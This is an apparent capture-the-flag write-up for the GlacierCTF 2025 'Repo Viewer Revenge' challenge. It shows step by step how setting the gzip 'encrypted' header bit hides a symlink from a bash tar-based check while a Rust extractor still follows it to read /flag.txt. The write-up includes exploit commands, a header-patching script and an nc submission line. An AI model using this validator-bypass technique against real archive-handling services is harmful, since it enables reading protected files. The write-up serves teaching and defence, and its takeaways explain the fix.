# Write-up_GlacierCTF 2025 Misc Repo Viewer Revenge

This is a nice beginner-friendly misc challenge about archives, symlinks, and a small difference between two gzip implementations.

---

## Challenge Overview

- The service asks you to send a **base64-encoded tar archive**.
- Inside the archive there should be a `README.md`, and the service will print its contents.
- Before extracting anything, a bash script tries to be “safe” and checks that there are **no symlinks** in the archive.
- If the check passes, a Rust binary called `repo-viewer` actually extracts the archive and prints `README.md`.

The goal is to make the service print the contents of `/flag.txt` instead of a normal README.

---

## Understanding the Setup

Relevant files:

- `challenge` – bash script that wraps everything.
- `repo-viewer` – Rust binary that reads and prints the README from the tar.
- `flag.txt` – flag on the server (copied to `/flag.txt` inside the container).

The important part of `challenge`:

```bash
read -d @ b64data

if [ "$(printf %s "${b64data}" | base64 -d | tar -tvzf - | grep '^[lh]' | wc -l)" -gt 0 ]; then
    echo "Symlink detected, aborting!"
    exit 1
fi

printf %s "${b64data}" | base64 -d | /app/repo-viewer
```

In plain language:

1. Read base64 data from the user until it sees `@`.
2. Decode it, and **list** the archive contents with `tar -tvzf -`.
   - If any entry line starts with `l` (symlink) or `h` (hardlink), it aborts.
3. If the check passes, it decodes the same data again and pipes it into `repo-viewer`.

So the bash script relies completely on `tar -tvzf` to tell it whether there are symlinks.

---

## Where the Bug Is

We need two facts:

1. **Gzip header**  
   A gzip file starts with a small header. Byte 3 is called `FLG` (flags).  
   One of the bits in this byte is `0x20`, which historically means “this stream is encrypted”.

2. **Different tools treat that flag differently**  
   - GNU `gzip` (and thus `tar -z`) **respects** this flag.  
     If you set the “encrypted” bit, it refuses to decompress or list the file.
   - The Rust stack used here (`async-compression` + `tokio_tar`) **ignores** this flag and happily decompresses the data anyway.

Putting it together:

- If we create a gzip-compressed tar that contains a **symlink** `README.md -> /flag.txt`.
- Then set the “encrypted” bit in the gzip header:
  - `tar -tvzf` fails with an error like “stdin: encrypted”.
  - The bash check sees **no output**, so it thinks “no files, no symlinks, all good” and passes.
  - `repo-viewer` still decompresses and extracts the tar, sees the symlinked `README.md`, and reads `/flag.txt`.

That’s the whole bug: **the validator and the real extractor disagree on how to handle the gzip flag.**

---

## Exploit Plan

Step-by-step idea:

1. Make a directory with a `README.md` that is a **symlink to `/flag.txt`**.
2. Create a **gzip-compressed tar** containing only that `README.md`.
3. Manually edit the gzip header to set the `0x20` bit in the `FLG` byte.
4. Base64-encode that patched archive and send it to the service, ending with `@`.
5. The service prints the contents of `/flag.txt` as if it were `README.md`.

---

## Step-by-Step (Manual Exploit)

You can reproduce the exploit manually (locally) like this.

### 1. Create the malicious tar.gz

```bash
mkdir -p /tmp/exploit
ln -sf /flag.txt /tmp/exploit/README.md
tar -czf /tmp/exploit.tar.gz -C /tmp/exploit README.md
```

Now `/tmp/exploit.tar.gz` contains a symlink `README.md -> /flag.txt`.

### 2. Patch the gzip header

We flip bit `0x20` in the 4th byte (index 3) of the gzip header:

```bash
python3 - <<'PY'
from pathlib import Path

p = Path("/tmp/exploit.tar.gz")
data = bytearray(p.read_bytes())

# data[3] is the FLG byte. Set bit 0x20 (encrypted).
data[3] |= 0x20

Path("/tmp/exploit_patched.gz").write_bytes(data)
PY
```

Quick sanity check:

- `tar -tvzf /tmp/exploit.tar.gz` → lists README and shows it’s a symlink.
- `tar -tvzf /tmp/exploit_patched.gz` → now errors with something like “stdin: encrypted”.

The bash script only checks the **output**, not the **exit code**, so if `tar` errors and prints nothing, it thinks there are no symlinks.

### 3. Send the payload to the remote

The challenge expects base64, then an `@`:

```bash
(base64 /tmp/exploit_patched.gz; echo @) | nc challs.glacierctf.com 13379
```

`repo-viewer` ignores the bogus flag, extracts the tar, follows the symlinked `README.md`, and prints `/flag.txt` → the flag.

---

## Solve Script (Python)

I also wrote a small script to automate all of this: `solve.py`.

Usage examples:

- Just build the exploit archive and print the payload:

  ```bash
  python3 solve.py
  ```

  This creates `exploit_patched.tar.gz` and prints the base64 + `@` payload you can pipe into `nc`.

- Automatically send to a remote server:

  ```bash
  python3 solve.py --host challs.glacierctf.com --port 13379
  ```

  The script:

  - Creates a temporary directory.
  - Makes `README.md` as a symlink to `/flag.txt`.
  - Packs it into a `tar.gz`.
  - Patches the gzip header to set the “encrypted” bit.
  - Base64-encodes the archive and appends `@`.
  - Optionally connects to the given host/port and sends the payload, then prints whatever the server responds (usually the flag).

See `solve.py` in this directory for the full code.

---

## Takeaways

- Validation must match the **real** parser: if you use tool A (`tar -tvzf`) to validate, but tool B (Rust libraries) to actually extract, they must agree on what is valid.
- If you treat “tool failed to read input” as “input is safe / empty”, you’re in trouble. Errors should usually mean **reject the input**, not “continue”.
- Symlink checks are easy to get wrong; ideally you parse the archive yourself (or use a safe library) and reject anything suspicious before extraction.

---

## Flag

`gctf{Ru5t_m4k3s_3v3Ry7h1ng_5eCuR3_71a9f2ed8}`
